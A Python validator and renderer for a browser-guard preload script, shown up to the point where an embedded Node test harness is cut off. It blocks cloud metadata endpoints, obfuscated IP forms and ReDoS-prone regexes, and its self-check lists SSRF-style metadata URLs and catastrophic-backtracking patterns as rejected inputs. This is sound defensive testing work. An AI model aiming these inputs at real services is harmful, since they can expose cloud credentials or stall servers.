#!/usr/bin/env python3
"""live-verify-guard.py -- config validator & renderer for bin/browser-guard.js.

Renders a static, CSP-safe preload script (zero dynamic code execution) suitable
for Playwright `context.addInitScript` or CDP `Page.addScriptToEvaluateOnNewDocument`,
enforcing localhost/preview host confinement, AST-level ReDoS regex validation,
and deterministic HTTP fault/latency injection rules.
"""
from __future__ import annotations

import sys

sys.dont_write_bytecode = True

import argparse
import ipaddress
import json
import pathlib
import re
import shutil
try:
    import re._constants as _re_constants  # Python 3.11+
    import re._parser as _re_parser
except ImportError:  # Python 3.9 - 3.10
    import sre_constants as _re_constants  # type: ignore[no-redef]
    import sre_parse as _re_parser  # type: ignore[no-redef]
import subprocess
import urllib.parse
from typing import Any, Dict, List, Optional, Sequence, Set, Tuple

SCRIPT_DIR = pathlib.Path(__file__).resolve().parent
GUARD_JS_PATH = SCRIPT_DIR / "browser-guard.js"

FORBIDDEN_HOSTNAMES = frozenset({
    "metadata.google.internal",
    "metadata",
    "metadata.goog",
    "instance-data",
})
FORBIDDEN_IPS = frozenset({
    "0.0.0.0",
    "::",
    "169.254.169.254",
    "100.100.100.200",
    "fd00:ec2::254",
})
CGNAT_NET = ipaddress.ip_network("100.64.0.0/10")
NUMERIC_HOST_SHORTHAND_RE = re.compile(
    r"^(?:0x[0-9a-f]+|[0-9]+|[0-9]+(?:\.[0-9xXa-fA-F]+){1,3})$",
    re.IGNORECASE,
)
STRICT_IPV4_RE = re.compile(r"^(?:0|[1-9][0-9]{0,2})(?:\.(?:0|[1-9][0-9]{0,2})){3}$")
FORBIDDEN_JS_PATTERNS = (
    re.compile(r"\beval\s*\("),
    re.compile(r"\bnew\s+(?:Async)?Function\s*\("),
)
REPEAT_OPS = frozenset({
    _re_constants.MAX_REPEAT,
    _re_constants.MIN_REPEAT,
})
ASSERT_OPS = frozenset({
    _re_constants.ASSERT,
    _re_constants.ASSERT_NOT,
})
ALLOWED_AT_CODES = frozenset({
    _re_constants.AT_BEGINNING,
    _re_constants.AT_END,
    _re_constants.AT_BOUNDARY,
    _re_constants.AT_NON_BOUNDARY,
})
ALLOWED_AST_OPS = frozenset({
    _re_constants.LITERAL,
    _re_constants.NOT_LITERAL,
    _re_constants.ANY,
    _re_constants.AT,
    _re_constants.IN,
    _re_constants.SUBPATTERN,
    _re_constants.BRANCH,
    _re_constants.MAX_REPEAT,
    _re_constants.MIN_REPEAT,
    _re_constants.ASSERT,
    _re_constants.ASSERT_NOT,
})
MAX_REGEX_CHOICE_NODES = 16
CSet = Tuple[bool, Set[int]]
EMPTY_CSET: CSet = (False, set())
ANY_CSET: CSet = (True, set())


def _strict_json_loads(raw: str) -> Any:
    def _bad_const(val: str) -> Any:
        raise ValueError(f"non-standard JSON constant {val!r} refused")

    return json.loads(raw, parse_constant=_bad_const)


def _js_safe_json_dumps(obj: Any) -> str:
    raw = json.dumps(obj, sort_keys=True)
    return (
        raw.replace("&", "\\u0026")
        .replace("<", "\\u003c")
        .replace(">", "\\u003e")
        .replace("\u2028", "\\u2028")
        .replace("\u2029", "\\u2029")
    )


HEX_CHARS = frozenset("0123456789abcdefABCDEF")
SAFE_ALNUM_ESCAPES = frozenset({"t", "n", "r", "f", "v", "d", "D", "w", "W", "s", "S"})


def _reject_python_only_syntax(pattern: str, flag_name: str) -> None:
    """Enforce strict cross-engine Python `re` <-> JS `RegExp` syntax parity using an explicit
    escape allowlist and rejecting `[]`, `[^]`, Python `(?...)` extensions, and possessive quantifiers."""
    n = len(pattern)
    i = 0
    in_class = False
    while i < n:
        ch = pattern[i]
        if ch == "\\":
            if i + 1 >= n:
                raise ValueError(f"{flag_name} regex {pattern!r} has trailing backslash")
            nxt = pattern[i + 1]
            if nxt == "x":
                if i + 3 >= n or not all(c in HEX_CHARS for c in pattern[i + 2 : i + 4]):
                    raise ValueError(f"{flag_name} regex {pattern!r} has malformed \\xHH escape")
                i += 4
                continue
            if nxt == "u":
                if i + 5 >= n or not all(c in HEX_CHARS for c in pattern[i + 2 : i + 6]):
                    raise ValueError(f"{flag_name} regex {pattern!r} has malformed \\uHHHH escape")
                i += 6
                continue
            if nxt in SAFE_ALNUM_ESCAPES:
                i += 2
                continue
            if not in_class and nxt in ("b", "B"):
                i += 2
                continue
            if not nxt.isalnum() and 0x20 <= ord(nxt) <= 0x7E:
                i += 2
                continue
            raise ValueError(
                f"{flag_name} regex {pattern!r} uses unsupported or cross-engine divergent escape '\\{nxt}'"
            )
        if in_class:
            if ch == "]":
                in_class = False
            i += 1
            continue
        if ch == "[":
            if i + 1 >= n:
                raise ValueError(f"{flag_name} regex {pattern!r} has unclosed '[' character class")
            if pattern[i + 1] == "]":
                raise ValueError(
                    f"{flag_name} regex {pattern!r} uses unescaped '[]' character class "
                    f"(divergent Python vs JS RegExp semantics; escape literal ']' as '\\]')"
                )
            if pattern[i + 1 : i + 3] == "^]":
                raise ValueError(
                    f"{flag_name} regex {pattern!r} uses unescaped '[^]' character class "
                    f"(divergent Python vs JS RegExp semantics; escape literal ']' as '[^\\]')"
                )
            in_class = True
            i += 2 if pattern[i + 1] == "^" else 1
            continue
        if ch == "(" and i + 1 < n and pattern[i + 1] == "?":
            rest = pattern[i + 2 :]
            if not rest.startswith((":", "=", "!", "<=", "<!")):
                raise ValueError(f"{flag_name} regex {pattern!r} uses Python-only (?...) extension unsupported in JS RegExp")
        if ch in ("*", "+", "?", "}") and i + 1 < n and pattern[i + 1] == "+":
            raise ValueError(f"{flag_name} regex {pattern!r} uses possessive quantifier unsupported in JS RegExp")
        i += 1
    if in_class:
        raise ValueError(f"{flag_name} regex {pattern!r} has unclosed '[' character class")


def _cset_union(a: CSet, b: CSet) -> CSet:
    if not a[0] and not b[0]:
        return False, a[1] | b[1]
    if a[0] and b[0]:
        return True, a[1] & b[1]
    if a[0] and not b[0]:
        return True, a[1] - b[1]
    return True, b[1] - a[1]


def _cset_overlaps(a: CSet, b: CSet) -> bool:
    if not a[0] and not b[0]:
        return bool(a[1] & b[1])
    if a[0] and b[0]:
        return True
    if a[0] and not b[0]:
        return bool(b[1] - a[1])
    return bool(a[1] - b[1])


def _in_charset(av: Sequence[Tuple[Any, Any]]) -> CSet:
    items = list(av)
    neg = bool(items and items[0][0] == _re_constants.NEGATE)
    entries = items[1:] if neg else items
    pts: Set[int] = set()
    for in_op, in_av in entries:
        if in_op == _re_constants.LITERAL:
            pts.add(int(in_av))
        elif in_op == _re_constants.RANGE:
            lo, hi = int(in_av[0]), int(in_av[1])
            if hi - lo > 2048:
                return ANY_CSET
            pts.update(range(lo, hi + 1))
        elif not neg and in_op == _re_constants.CATEGORY:
            if in_av == _re_constants.CATEGORY_DIGIT:
                pts.update(range(ord("0"), ord("9") + 1))
            elif in_av == _re_constants.CATEGORY_WORD:
                pts.update(range(ord("0"), ord("9") + 1))
                pts.update(range(ord("A"), ord("Z") + 1))
                pts.update(range(ord("a"), ord("z") + 1))
                pts.add(ord("_"))
            else:
                return ANY_CSET
        else:
            return ANY_CSET
    return (True, pts) if neg else (False, pts)


def _item_can_match_empty(op: Any, av: Any) -> bool:
    if op == _re_constants.AT or op in ASSERT_OPS:
        return True
    if op in REPEAT_OPS:
        return int(av[0]) == 0 or _seq_can_match_empty(av[2])
    if op == _re_constants.SUBPATTERN:
        return _seq_can_match_empty(av[3])
    if op == _re_constants.BRANCH:
        return any(_seq_can_match_empty(br) for br in av[1])
    return False


def _seq_can_match_empty(items: Sequence[Tuple[Any, Any]]) -> bool:
    return all(_item_can_match_empty(op, av) for op, av in items)


def _branch_first_charset(items: Sequence[Tuple[Any, Any]]) -> CSet:
    """Return finite/cofinite `(negated, codepoints)` for all possible first-matched chars of `items`."""
    acc: CSet = EMPTY_CSET
    for op, av in items:
        if op == _re_constants.AT or op in ASSERT_OPS:
            continue
        if op == _re_constants.SUBPATTERN:
            cur = _branch_first_charset(av[3])
        elif op == _re_constants.LITERAL:
            cur = (False, {int(av)})
        elif op == _re_constants.NOT_LITERAL:
            cur = (True, {int(av)})
        elif op == _re_constants.ANY:
            return ANY_CSET
        elif op == _re_constants.IN:
            cur = _in_charset(av)
        elif op in REPEAT_OPS:
            cur = _branch_first_charset(av[2])
        elif op == _re_constants.BRANCH:
            cur = EMPTY_CSET
            for br in av[1]:
                cur = _cset_union(cur, _branch_first_charset(br))
        else:
            return ANY_CSET

        acc = _cset_union(acc, cur)
        if acc == ANY_CSET and not _item_can_match_empty(op, av):
            return ANY_CSET
        if not _item_can_match_empty(op, av):
            return acc
    return acc


def _all_chars_in_seq(items: Sequence[Tuple[Any, Any]]) -> CSet:
    """Union of all character sets matched anywhere inside `items`."""
    acc: CSet = EMPTY_CSET
    for op, av in items:
        if op == _re_constants.AT or op in ASSERT_OPS:
            continue
        if op == _re_constants.LITERAL:
            acc = _cset_union(acc, (False, {int(av)}))
        elif op == _re_constants.NOT_LITERAL:
            acc = _cset_union(acc, (True, {int(av)}))
        elif op == _re_constants.ANY:
            return ANY_CSET
        elif op == _re_constants.IN:
            acc = _cset_union(acc, _in_charset(av))
        elif op == _re_constants.SUBPATTERN:
            acc = _cset_union(acc, _all_chars_in_seq(av[3]))
        elif op in REPEAT_OPS:
            acc = _cset_union(acc, _all_chars_in_seq(av[2]))
        elif op == _re_constants.BRANCH:
            for br in av[1]:
                acc = _cset_union(acc, _all_chars_in_seq(br))
        else:
            return ANY_CSET
    return acc


def _seq_has_multi_repeat(items: Sequence[Tuple[Any, Any]]) -> bool:
    for op, av in items:
        if op in REPEAT_OPS:
            max_rep = av[1]
            if max_rep == _re_constants.MAXREPEAT or int(max_rep) > 1:
                return True
            if _seq_has_multi_repeat(av[2]):
                return True
        elif op == _re_constants.SUBPATTERN:
            if _seq_has_multi_repeat(av[3]):
                return True
        elif op == _re_constants.BRANCH:
            if any(_seq_has_multi_repeat(br) for br in av[1]):
                return True
        elif op in ASSERT_OPS:
            if _seq_has_multi_repeat(av[1]):
                return True
    return False


def _validate_ast_op_compat(op: Any, av: Any, state_counts: Dict[str, int]) -> None:
    if op not in ALLOWED_AST_OPS:
        raise ValueError(f"unsupported or unsafe regex opcode {op!r} (backreference/atomic/possessive/conditional)")
    if op == _re_constants.AT and av not in ALLOWED_AT_CODES:
        raise ValueError("Python-only regex anchor unsupported in JS RegExp")
    if op == _re_constants.SUBPATTERN:
        if int(av[1] or 0) != 0 or int(av[2] or 0) != 0:
            raise ValueError("inline regex flags unsupported in JS RegExp")
    if op in REPEAT_OPS or op in ASSERT_OPS:
        state_counts["choices"] += 1
    elif op == _re_constants.BRANCH:
        state_counts["choices"] += max(1, len(av[1]) - 1)
    if state_counts["choices"] > MAX_REGEX_CHOICE_NODES:
        raise ValueError("regex exceeds maximum quantifier/alternation complexity budget")


def _check_lookaround_body(subpattern: Any, state_counts: Dict[str, int]) -> None:
    """Lookarounds (`(?=...)`, `(?!...)`, `(?<=...)`, `(?<!...)`) must be bounded star-height-0
    predicates with zero nested lookarounds and zero unbounded/multi quantifiers."""
    for op, av in list(subpattern):
        _validate_ast_op_compat(op, av, state_counts)
        if op in ASSERT_OPS:
            raise ValueError("nested lookaround assertion ReDoS risk")
        if op in REPEAT_OPS:
            _min_rep, max_rep, body = av
            if max_rep == _re_constants.MAXREPEAT or int(max_rep) > 1:
                raise ValueError("unbounded/multi quantifier inside lookaround assertion ReDoS risk")
            _check_lookaround_body(body, state_counts)
        elif op == _re_constants.SUBPATTERN:
            _check_lookaround_body(av[3], state_counts)
        elif op == _re_constants.BRANCH:
            for br in av[1]:
                _check_lookaround_body(br, state_counts)


def _check_repeat_seq(
    items_raw: Sequence[Tuple[Any, Any]],
    suffix_follow: CSet,
    state_counts: Dict[str, int],
) -> None:
    """LL(1) ambiguity & star-height check inside a repeated group `body+` (`suffix_follow` = what can follow `items_raw`)."""
    items = list(items_raw)
    n = len(items)
    next_follow: List[CSet] = [EMPTY_CSET] * (n + 1)
    next_follow[n] = suffix_follow
    for idx in range(n - 1, -1, -1):
        op_i, av_i = items[idx]
        item_first = _branch_first_charset([(op_i, av_i)])
        if _item_can_match_empty(op_i, av_i):
            next_follow[idx] = _cset_union(item_first, next_follow[idx + 1])
        else:
            next_follow[idx] = item_first

    for idx, (op, av) in enumerate(items):
        _validate_ast_op_compat(op, av, state_counts)
        f_after = next_follow[idx + 1]
        if op in ASSERT_OPS:
            raise ValueError("lookaround assertion inside repeated group ReDoS risk")
        if op in REPEAT_OPS:
            min_rep, max_rep, body = av
            is_unbounded_or_multi = (max_rep == _re_constants.MAXREPEAT) or (int(max_rep) > 1)
            if is_unbounded_or_multi:
                raise ValueError("nested quantifier ReDoS risk")
            if int(min_rep) == 0:
                if _seq_can_match_empty(body):
                    raise ValueError("nullable body inside optional quantifier ReDoS risk")
                opt_first = _branch_first_charset(body)
                if _cset_overlaps(opt_first, f_after):
                    raise ValueError("ambiguous optional atom inside repeated group ReDoS risk")
            _check_repeat_seq(body, f_after, state_counts)
        elif op == _re_constants.SUBPATTERN:
            _check_repeat_seq(av[3], f_after, state_counts)
        elif op == _re_constants.BRANCH:
            branches = list(av[1])
            seen_eff: List[CSet] = []
            nullable_count = 0
            for br in branches:
                br_nullable = _seq_can_match_empty(br)
                if br_nullable:
                    nullable_count += 1
                    if nullable_count > 1:
                        raise ValueError("duplicate nullable alternation branch inside repeat ReDoS risk")
                br_first = _branch_first_charset(br)
                eff = _cset_union(br_first, f_after) if br_nullable else br_first
                for prev_eff in seen_eff:
                    if _cset_overlaps(eff, prev_eff):
                        raise ValueError("overlapping repeated alternation ReDoS risk")
                seen_eff.append(eff)
                _check_repeat_seq(br, f_after, state_counts)


def _check_sre_top(
    subpattern: Any,
    state_counts: Dict[str, int],
    suffix_follow: CSet = EMPTY_CSET,
    suffix_has_multi: bool = False,
) -> None:
    items = list(subpattern)
    n = len(items)
    next_follow: List[CSet] = [EMPTY_CSET] * (n + 1)
    next_has_multi: List[bool] = [False] * (n + 1)
    next_follow[n] = suffix_follow
    next_has_multi[n] = suffix_has_multi
    for idx in range(n - 1, -1, -1):
        op_i, av_i = items[idx]
        item_first = _branch_first_charset([(op_i, av_i)])
        if _item_can_match_empty(op_i, av_i):
            next_follow[idx] = _cset_union(item_first, next_follow[idx + 1])
        else:
            next_follow[idx] = item_first
        next_has_multi[idx] = next_has_multi[idx + 1] or _seq_has_multi_repeat([(op_i, av_i)])

    for idx, (op, av) in enumerate(items):
        _validate_ast_op_compat(op, av, state_counts)
        f_after = next_follow[idx + 1]
        after_multi = next_has_multi[idx + 1]
        if op in ASSERT_OPS:
            _check_lookaround_body(av[1], state_counts)
        elif op in REPEAT_OPS:
            min_rep, max_rep, body = av
            is_unbounded_or_multi = (max_rep == _re_constants.MAXREPEAT) or (int(max_rep) > 1)
            if is_unbounded_or_multi:
                if _seq_can_match_empty(body):
                    raise ValueError("nullable body inside unbounded/multi quantifier ReDoS risk")
                body_chars = _all_chars_in_seq(body)
                if _cset_overlaps(body_chars, f_after):
                    state_counts["ambiguous_exits"] += 1
                    if after_multi or state_counts["ambiguous_exits"] > 1:
                        raise ValueError("overlapping sequential quantifiers polynomial/exponential ReDoS risk")
                iter_follow = _branch_first_charset(body)
                _check_repeat_seq(body, iter_follow, state_counts)
            else:
                _check_sre_top(body, state_counts, f_after, after_multi)
        elif op == _re_constants.SUBPATTERN:
            _check_sre_top(av[3], state_counts, f_after, after_multi)
        elif op == _re_constants.BRANCH:
            base_ambig = state_counts["ambiguous_exits"]
            max_ambig = base_ambig
            for br in av[1]:
                state_counts["ambiguous_exits"] = base_ambig
                _check_sre_top(br, state_counts, f_after, after_multi)
                if state_counts["ambiguous_exits"] > max_ambig:
                    max_ambig = state_counts["ambiguous_exits"]
            state_counts["ambiguous_exits"] = max_ambig


def _validate_regex(pattern: str, flag_name: str) -> str:
    if not isinstance(pattern, str) or not pattern or len(pattern) > 256:
        raise ValueError(f"{flag_name} must be a non-empty regex <= 256 chars")
    if "\x00" in pattern or "\n" in pattern or "\r" in pattern:
        raise ValueError(f"{flag_name} must not contain control characters")
    _reject_python_only_syntax(pattern, flag_name)
    try:
        re.compile(pattern)
        parsed = _re_parser.parse(pattern)
        state = getattr(parsed, "state", None)
        if state is not None and getattr(state, "groupdict", None):
            raise ValueError("Python named groups unsupported in cross-engine validator")
        _check_sre_top(parsed, {"choices": 0, "ambiguous_exits": 0})
    except (re.error, ValueError) as exc:
        raise ValueError(f"invalid or unsafe {flag_name} regex {pattern!r}: {exc}") from exc
    return pattern


def _validate_origin_or_url(raw_url: str, localhost_only: bool, flag_name: str) -> str:
    if not raw_url or "\x00" in raw_url or "\\" in raw_url or any(ch.isspace() for ch in raw_url):
        raise ValueError(f"invalid {flag_name} (whitespace, NUL, or backslash refused): {raw_url!r}")
    parsed = urllib.parse.urlsplit(raw_url)
    if parsed.scheme not in ("http", "https"):
        raise ValueError(f"{flag_name} must use http:// or https:// scheme: {raw_url!r}")
    if parsed.username is not None or parsed.password is not None:
        raise ValueError(f"{flag_name} must not embed userinfo credentials: {raw_url!r}")
    if "%" in parsed.netloc:
        raise ValueError(f"{flag_name} percent-encoded authority/hostname refused: {raw_url!r}")
    raw_host = (parsed.hostname or "").lower()
    if not raw_host:
        raise ValueError(f"{flag_name} missing hostname: {raw_url!r}")

    # Normalize Unicode IDNA label separators (U+3002, U+FF0E, U+FF61) and punycode BEFORE IP/metadata checks!
    if ":" not in raw_host:
        norm_dots = (
            raw_host.replace("\u3002", ".")
            .replace("\uff0e", ".")
            .replace("\uff61", ".")
        )
        if norm_dots.endswith(".") or ".." in norm_dots or norm_dots.startswith("."):
            raise ValueError(f"{flag_name} malformed or trailing-dot hostname refused: {raw_url!r}")
        if not norm_dots.isascii():
            try:
                raw_host = norm_dots.encode("idna").decode("ascii").lower()
            except UnicodeError as exc:
                raise ValueError(f"{flag_name} invalid IDNA hostname {raw_url!r}: {exc}") from exc
        else:
            raw_host = norm_dots
    elif raw_host.endswith("."):
        raise ValueError(f"{flag_name} trailing-dot hostname refused: {raw_url!r}")

    if raw_host in FORBIDDEN_HOSTNAMES or raw_host in FORBIDDEN_IPS:
        raise ValueError(f"{flag_name} host {raw_host!r} is forbidden (wildcard/metadata address)")

    # Reject non-canonical integer/hex/octal IPv4 shorthands (e.g. http://0:8000, http://2852039166/, http://127.1, 0177.0.0.1)
    if ":" not in raw_host and NUMERIC_HOST_SHORTHAND_RE.match(raw_host):
        if not STRICT_IPV4_RE.match(raw_host):
            raise ValueError(f"{flag_name} non-canonical numeric IP shorthand refused: {raw_host!r}")

    ip_obj: Optional[Any] = None
    try:
        ip_obj = ipaddress.ip_address(raw_host)
    except ValueError:
        if ":" in raw_host:
            raise ValueError(f"{flag_name} invalid IPv6 literal: {raw_host!r}")

    if ip_obj is not None:
        effective_ips = [ip_obj]
        mapped = getattr(ip_obj, "ipv4_mapped", None)
        if mapped is not None:
            effective_ips.append(mapped)
        sixtofour = getattr(ip_obj, "sixtofour", None)
        if sixtofour is not None:
            effective_ips.append(sixtofour)
        for chk_ip in effective_ips:
            if (
                str(chk_ip).lower() in FORBIDDEN_IPS
                or chk_ip.is_unspecified
                or chk_ip.is_link_local
                or chk_ip.is_multicast
                or (chk_ip.is_reserved and not chk_ip.is_loopback)
                or (isinstance(chk_ip, ipaddress.IPv4Address) and chk_ip in CGNAT_NET)
            ):
                raise ValueError(f"{flag_name} IP {raw_host!r} is forbidden (unspecified/link-local/CGNAT/metadata/reserved)")
        if mapped is not None:
            raise ValueError(
                f"{flag_name} IPv4-mapped IPv6 literal {raw_host!r} refused; "
                f"use standard IPv4 literal {mapped} instead"
            )
        if localhost_only and not ip_obj.is_loopback:
            raise ValueError(f"{flag_name} IP {raw_host!r} refused under --localhost-only")
        if not localhost_only and not ip_obj.is_loopback and (ip_obj.is_private or not ip_obj.is_global):
            raise ValueError(f"{flag_name} non-global/private IP {raw_host!r} refused (incl. cloud/VPC ranges)")
    else:
        if localhost_only and raw_host != "localhost":
            raise ValueError(
                f"{flag_name} host {raw_host!r} refused under --localhost-only "
                f"(pass --allow-non-localhost --reason TEXT with explicit --target-url/--allow-origin for an ephemeral preview host)"
            )

    try:
        port = parsed.port
    except ValueError as exc:
        raise ValueError(f"invalid port in {flag_name}: {raw_url!r}") from exc
    if (parsed.scheme == "http" and port == 80) or (parsed.scheme == "https" and port == 443):
        port = None
    host_fmt = f"[{ip_obj.compressed}]" if ip_obj is not None and ip_obj.version == 6 else raw_host
    origin = f"{parsed.scheme}://{host_fmt}" + (f":{port}" if port is not None else "")
    return origin.lower()


def _validate_fault_spec(raw_json: str) -> Dict[str, Any]:
    try:
        obj = _strict_json_loads(raw_json)
    except ValueError as exc:
        raise ValueError(f"invalid --fault JSON: {exc}") from exc
    if not isinstance(obj, dict):
        raise ValueError("--fault must be a JSON object")
    allowed_keys = {"urlPattern", "method", "status", "body", "headers", "delayMs"}
    extra = set(obj.keys()) - allowed_keys
    if extra:
        raise ValueError(f"unknown key(s) in --fault: {sorted(extra)}")
    url_pat = obj.get("urlPattern")
    if not isinstance(url_pat, str):
        raise ValueError("--fault requires string 'urlPattern'")
    _validate_regex(url_pat, "--fault.urlPattern")

    method = obj.get("method", "*")
    if not isinstance(method, str) or method.upper() not in ("*", "GET", "HEAD", "OPTIONS", "POST", "PUT", "PATCH", "DELETE"):
        raise ValueError(f"invalid --fault.method: {method!r}")

    status = obj.get("status", 503)
    if type(status) is not int or status < 100 or status > 599:
        raise ValueError("--fault.status must be an integer in 100..599")

    delay_ms = obj.get("delayMs", 0)
    if type(delay_ms) is not int or delay_ms < 0 or delay_ms > 30000:
        raise ValueError("--fault.delayMs must be an integer in 0..30000")

    body = obj.get("body", '{"error":"injected_fault"}')
    if not isinstance(body, str) or len(body) > 65536:
        raise ValueError("--fault.body must be a string <= 65536 chars")

    headers_in = obj.get("headers", {"content-type": "application/json"})
    if not isinstance(headers_in, dict) or not all(isinstance(k, str) and isinstance(v, str) for k, v in headers_in.items()):
        raise ValueError("--fault.headers must be a string-to-string object")

    return {
        "urlPattern": url_pat,
        "method": method.upper(),
        "status": status,
        "delayMs": delay_ms,
        "body": body,
        "headers": headers_in,
    }


def render_init_script(
    allow_read_post: Optional[Sequence[str]] = None,
    fault_jsons: Optional[Sequence[str]] = None,
    target_url: Optional[str] = None,
    allow_origins: Optional[Sequence[str]] = None,
    localhost_only: bool = True,
    non_localhost_reason: str = "",
    guard_js_path: pathlib.Path = GUARD_JS_PATH,
) -> Dict[str, Any]:
    if not localhost_only and not non_localhost_reason.strip():
        raise ValueError("--allow-non-localhost requires a non-empty --reason")
    if not guard_js_path.is_file() or guard_js_path.is_symlink():
        raise ValueError(f"missing or symlinked browser-guard.js at {guard_js_path}")

    guard_src = guard_js_path.read_text(encoding="utf-8")
    for rx in FORBIDDEN_JS_PATTERNS:
        if rx.search(guard_src):
            raise ValueError(f"browser-guard.js contains forbidden dynamic execution pattern: {rx.pattern}")

    origins: List[str] = []
    if target_url:
        origins.append(_validate_origin_or_url(target_url, localhost_only, "--target-url"))
    for raw_o in allow_origins or []:
        cand = _validate_origin_or_url(raw_o, localhost_only, "--allow-origin")
        if cand not in origins:
            origins.append(cand)
    if not localhost_only and not origins:
        raise ValueError("--allow-non-localhost requires explicit --target-url and/or --allow-origin")

    read_post_list = [_validate_regex(p, "--allow-read-post") for p in (allow_read_post or [])]
    fault_list = [_validate_fault_spec(f) for f in (fault_jsons or [])]

    cfg = {
        "localhostOnly": bool(localhost_only),
        "allowOrigins": origins,
        "allowReadPostPatterns": read_post_list,
        "faultRules": fault_list,
    }
    cfg_literal = _js_safe_json_dumps(cfg)
    script = f"globalThis.__SM_BROWSER_GUARD_CONFIG__ = {cfg_literal};\n{guard_src}"
    return {"config": cfg, "script": script}


def _run_selfcheck() -> int:
    # 1. Static & host confinement checks
    out = render_init_script(
        allow_read_post=[r"^/graphql$", r"^/api/v1/search</script>$"],
        fault_jsons=[json.dumps({"urlPattern": r"^/api/flaky$", "method": "GET", "status": 502, "body": '{"err":"bad_gateway"}'})],
        target_url="http://127.0.0.1:3000/app",
        localhost_only=True,
    )
    script = out["script"]
    assert "</script>" not in script, "unescaped </script> leaked into rendered init script"
    for rx in FORBIDDEN_JS_PATTERNS:
        assert not rx.search(script), f"forbidden JS construct {rx.pattern} found"

    # Reject non-localhost, wildcard IPv4/IPv6, IPv4-mapped IMDS, AWS IPv6 IMDS, integer/octal IPs, trailing dots, and ReDoS
    for bad_kwargs in (
        {"target_url": "https://prod.example.com/app", "localhost_only": True},
        {"target_url": "http://0.0.0.0:8000", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://[::]:8000", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://0:8000", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://2852039166/", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://169.254.169.254/latest/meta-data/", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://169.254.169.254./", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://[::ffff:169.254.169.254]/", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://[::ffff:127.0.0.1]:3000/app", "localhost_only": True},
        {"target_url": "http://[fd00:ec2::254]/", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://100.64.0.1/", "localhost_only": False, "non_localhost_reason": "test"},
        {"target_url": "http://user:pass@localhost:3000", "localhost_only": True},
        {"allow_read_post": ["(a+)+$"], "localhost_only": True},
        {"allow_read_post": ["((a+))+$"], "localhost_only": True},
        {"allow_read_post": ["(a{1,5})+$"], "localhost_only": True},
        {"allow_read_post": ["(a|aa)+$"], "localhost_only": True},
        {"allow_read_post": ["(a|a)+$"], "localhost_only": True},
        {"allow_read_post": ["((ab?)(b?a))+$"], "localhost_only": True},
        {"allow_read_post": ["^/api/((v1/?)(/?items))+$"], "localhost_only": True},
        {"allow_read_post": ["^/api/(v1/?|/v1)+$"], "localhost_only": True},
        {"allow_read_post": ["^(ab?|b)+$"], "localhost_only": True},
        {"allow_read_post": ["^((ab|cb?)(b?a))+$"], "localhost_only": True},
        {"allow_read_post": ["^((?:ab?)?b)+$"], "localhost_only": True},
        {"allow_read_post": ["^(?=(a+)+$)b"], "localhost_only": True},
        {"allow_read_post": ["^((?=a))+$"], "localhost_only": True},
        {"allow_read_post": ["(a?b|b)+$"], "localhost_only": True},
        {"allow_read_post": ["(a?a)+$"], "localhost_only": True},
        {"allow_read_post": ["(?i)^/graphql$"], "localhost_only": True},
        {"allow_read_post": ["(?>a+)$"], "localhost_only": True},
        {"allow_read_post": ["^/api/a++$"], "localhost_only": True},
        {"allow_read_post": ["^(a)(?(1)b|c)$"], "localhost_only": True},
        {"allow_read_post": ["(?#comment)^/graphql$"], "localhost_only": True},
        {"allow_read_post": [r"^(a+)\1$"], "localhost_only": True},
        {"allow_read_post": ["^[]|/.*[a-z]"], "localhost_only": True},
        {"allow_read_post": ["^[^]((a+))+]$"], "localhost_only": True},
        {"allow_read_post": ["^[^](?i)/api/flaky$]"], "localhost_only": True},
        {"allow_read_post": ["^a+a+a+a+a+a+a+a+a+a+a+a+b$"], "localhost_only": True},
        {"allow_read_post": ["^.*a.*a.*a.*a.*a.*a.*a.*a.*a.*a.*a.*a$"], "localhost_only": True},
        {"allow_read_post": ["^/api/.+/.+/.+/.+/.+/.+/.+/.+/.+/graphql$"], "localhost_only": True},
        {"allow_read_post": ["^a+a+$"], "localhost_only": True},
        {"allow_read_post": ["^(?:a+)?a+b$"], "localhost_only": True},
        {"allow_read_post": ["^(?=.*a)(?=.*b).*c$"], "localhost_only": True},
        {"allow_read_post": [".+(?=.+(?=.+(?=.+(?=.+(?=.+(?=.+(?=.+!)))))))"], "localhost_only": True},
        {"allow_read_post": ["^a+(?=a+(?=a+(?=a+(?=a+(?=a+(?=a+(?=a+b)))))))$"], "localhost_only": True},
        {"allow_read_post": [r"^(\a|a)+!$"], "localhost_only": True},
        {"allow_read_post": [r"^(\N{HYPHEN-MINUS}|N\{HYPHEN-MINUS\})+!$"], "localhost_only": True},
        {"allow_read_post": [r"^[\N{HYPHEN-MINUS}]$"], "localhost_only": True},
        {"allow_read_post": ["^((a?)?b)+!$"], "localhost_only": True},
        {"localhost_only": False, "non_localhost_reason": "   "},
        {"localhost_only": False, "non_localhost_reason": "preview without origin"},
    ):
        try:
            render_init_script(**bad_kwargs)
            raise AssertionError(f"expected ValueError for {bad_kwargs}")
        except ValueError:
            pass

    ipv6_loop = render_init_script(
        allow_read_post=[
            r"^(?!/api/admin)/api/v[0-9]+/(?:graphql|search)$",
            r"^/api/[^/]+/[^/]+/graphql$",
        ],
        target_url="http://[::1]:3000/app",
        localhost_only=True,
    )
    assert ipv6_loop["config"]["allowOrigins"] == ["http://[::1]:3000"]

    prev = render_init_script(
        target_url="https://pr-42-preview.example.test:443/dashboard",
        localhost_only=False,
        non_localhost_reason="ephemeral PR preview verification",
    )
    assert prev["config"]["allowOrigins"] == ["https://pr-42-preview.example.test"]

    # 2. Live JS runtime verification via node (when installed): test BOTH localhost_only=True AND preview mode!
    node_bin = shutil.which("node")
    if node_bin:
        harness = r"""
const fs = require('fs');
const vm = require('vm');
const payload = JSON.parse(fs.readFileSync(0, 'utf8'));

function runSuite(initScript, pageHref, docBaseURI) {
  const sentFetches = [];
  const openedXhrs = [];
  class FakeElement {
    constructor(attrs, baseURI) { this._attrs = attrs || {}; this.baseURI = baseURI || docBaseURI || pageHref; }
    getAttribute(k) { return Object.prototype.hasOwnProperty.call(this._attrs, k) ? this._attrs[k] : null; }
  }
  class FakeForm extends FakeElement {
    submit() {}
    requestSubmit() {}
  }
  class FakeXHR {
    constructor() { this.status = 200; this._l = {}; }
